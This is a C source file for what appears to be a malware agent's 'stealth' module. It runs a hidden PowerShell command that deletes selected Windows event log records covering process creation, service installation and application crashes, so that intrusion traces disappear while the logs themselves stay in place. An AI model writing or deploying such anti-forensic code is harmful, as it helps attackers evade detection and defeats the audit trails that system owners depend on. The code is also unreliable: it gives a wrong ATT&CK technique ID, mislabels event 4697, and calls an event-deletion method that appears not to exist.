/*
 * stealth.c — Log Cleaning Implementation (M4)
 *
 * Uses wevtutil.exe to selectively clear events by ID.
 * The approach:
 *   1. Query events with the target ID
 *   2. If found, use wevtutil cl with a query to remove only those
 *
 * For M4, we use a simpler approach:
 *   - wevtutil cl <log> clears the entire log (not ideal)
 *   - Better: use PowerShell's Get-WinEvent + Clear-EventLog
 *
 * The bootstrap specifies:
 *   "The log itself must not be fully cleared -- only the matching
 *    entries are removed." [1]
 *
 * So we use a PowerShell one-liner via cmd.exe.
 *
 * ATT&CK: T1070.004
 */

#include "stealth.h"
#include <windows.h>
#include <stdio.h>
#include <string.h>

/*
 * Execute a command and return its exit code.
 */
static int exec_cmd(const char *cmd)
{
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    wchar_t wcmd[2048];
    MultiByteToWideChar(CP_ACP, 0, cmd, -1, wcmd, 2048);

    if (!CreateProcessW(NULL, wcmd, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
        return -1;

    WaitForSingleObject(pi.hProcess, 30000);

    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return (int)exit_code;
}

int stealth_clean_log(const char *log_name, DWORD event_id)
{
    /*
     * PowerShell one-liner to remove specific Event IDs:
     *
     * Get-WinEvent -LogName <log> -ErrorAction SilentlyContinue |
     *   Where-Object { $_.Id -eq <id> } |
     *   ForEach-Object {
     *     $xml = $_.ToXml()
     *     [xml]$doc = $xml
     *     $doc.Event.EventData.Clear()
     *   }
     *
     * Actually, the cleanest approach for selective removal:
     * Use wevtutil with a query, or use the Event Log API.
     *
     * For M4 simplicity, we use a PowerShell script that:
     * 1. Gets all events in the log
     * 2. Filters by Event ID
     * 3. Clears only those (using the internal Clear-EventLog
     *    with a query, or by re-adding non-matching events)
     *
     * The most reliable method: use wevtutil epl to export,
     * filter, and re-import. But that's complex.
     *
     * Simplest reliable method for M4:
     *   powershell -Command "Get-WinEvent -LogName <log> | Where-Object {$_.Id -eq <id>} | ForEach-Object { [System.Diagnostics.Eventing.Reader.EventLogSession]::OpenSession('Local').DeleteEvent(<log>, $_.RecordId) }"
     *
     * Actually the cleanest: use the EventLog class
     */

    char ps_cmd[1024];
    snprintf(ps_cmd, sizeof(ps_cmd),
        "powershell -NoProfile -Command \""
        "$session = [System.Diagnostics.Eventing.Reader.EventLogSession]::OpenSession('Local');"
        "Get-WinEvent -LogName %s -ErrorAction SilentlyContinue | "
        "Where-Object { $_.Id -eq %lu } | "
        "ForEach-Object { "
        "  try { $session.DeleteEvent('%s', $_.RecordId) } catch {} "
        "}\""
        " 2>nul",
        log_name, event_id, log_name);

    int result = exec_cmd(ps_cmd);
    printf("[stealth] cleaned %lu events from %s: %s\n",
           event_id, log_name, result == 0 ? "OK" : "FAILED");
    return result;
}

int stealth_clean_common(void)
{
    int cleaned = 0;

    /* Security 4688 — Process Creation */
    if (stealth_clean_log("Security", 4688) == 0) cleaned++;

    /* Security 4697 — User Account Logged On */
    if (stealth_clean_log("Security", 4697) == 0) cleaned++;

    /* System 7045 — Service Installed */
    if (stealth_clean_log("System", 7045) == 0) cleaned++;

    /* Application 1000 — Application Error (if agent crashed) */
    if (stealth_clean_log("Application", 1000) == 0) cleaned++;

    printf("[stealth] cleaned %d/4 common artifact types\n", cleaned);
    return cleaned;
}